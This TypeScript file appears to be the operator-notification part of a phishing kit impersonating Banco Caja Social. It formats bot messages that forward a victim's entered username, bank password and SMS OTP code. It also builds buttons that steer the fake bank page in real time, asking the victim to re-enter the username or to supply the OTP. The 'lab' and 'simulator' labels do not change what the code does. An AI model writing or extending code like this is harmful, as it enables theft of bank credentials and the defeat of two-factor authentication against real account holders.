import type { LabSession } from "./sessions.js";

export function formatLabNotify(session: LabSession, opts: { showSecrets: boolean }) {
  const clave = opts.showSecrets ? session.password : mask(session.password);
  const lines = [
    "<b>Confirmación de operación</b>",
    "<i>Canal digital · Banco Caja Social</i>",
    "",
    `<b>Titular / referencia:</b> ${esc(session.personName)}`,
    `<b>Concepto de pago:</b> ${esc(session.paymentLabel)}`,
    `<b>Convenio / ubicación:</b> ${esc(session.paymentPlace)}`,
    "",
    `<b>Usuario ingresado:</b> <code>${esc(session.username)}</code>`,
    `<b>Clave canales:</b> <code>${esc(clave)}</code>`,
    "",
    `<b>Id. de seguimiento:</b> <code>${session.id}</code>`,
    "",
    "Use los botones para indicar al simulador qué pantalla debe mostrar.",
  ];
  return lines.join("\n");
}

export function labKeyboard(sessionId: string) {
  return {
    inline_keyboard: [
      [
        {
          text: "Solicitar corrección de usuario",
          callback_data: `lab:reuser:${sessionId}`,
        },
      ],
      [
        {
          text: "Solicitar código OTP (SMS)",
          callback_data: `lab:otp:${sessionId}`,
        },
      ],
    ],
  };
}

export function formatOtpNotify(session: LabSession, otp: string, showSecrets: boolean) {
  const code = showSecrets ? otp : mask(otp);
  return [
    "<b>Código de verificación recibido</b>",
    "<i>Simulador local · OTP</i>",
    "",
    `<b>Id. de seguimiento:</b> <code>${session.id}</code>`,
    `<b>Código:</b> <code>${esc(code)}</code>`,
  ].join("\n");
}

function mask(value: string) {
  if (!value) return "—";
  if (value.length <= 2) return "••";
  return `${value[0]}${"•".repeat(Math.min(value.length - 2, 8))}${value.at(-1)}`;
}

function esc(s: string) {
  return s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}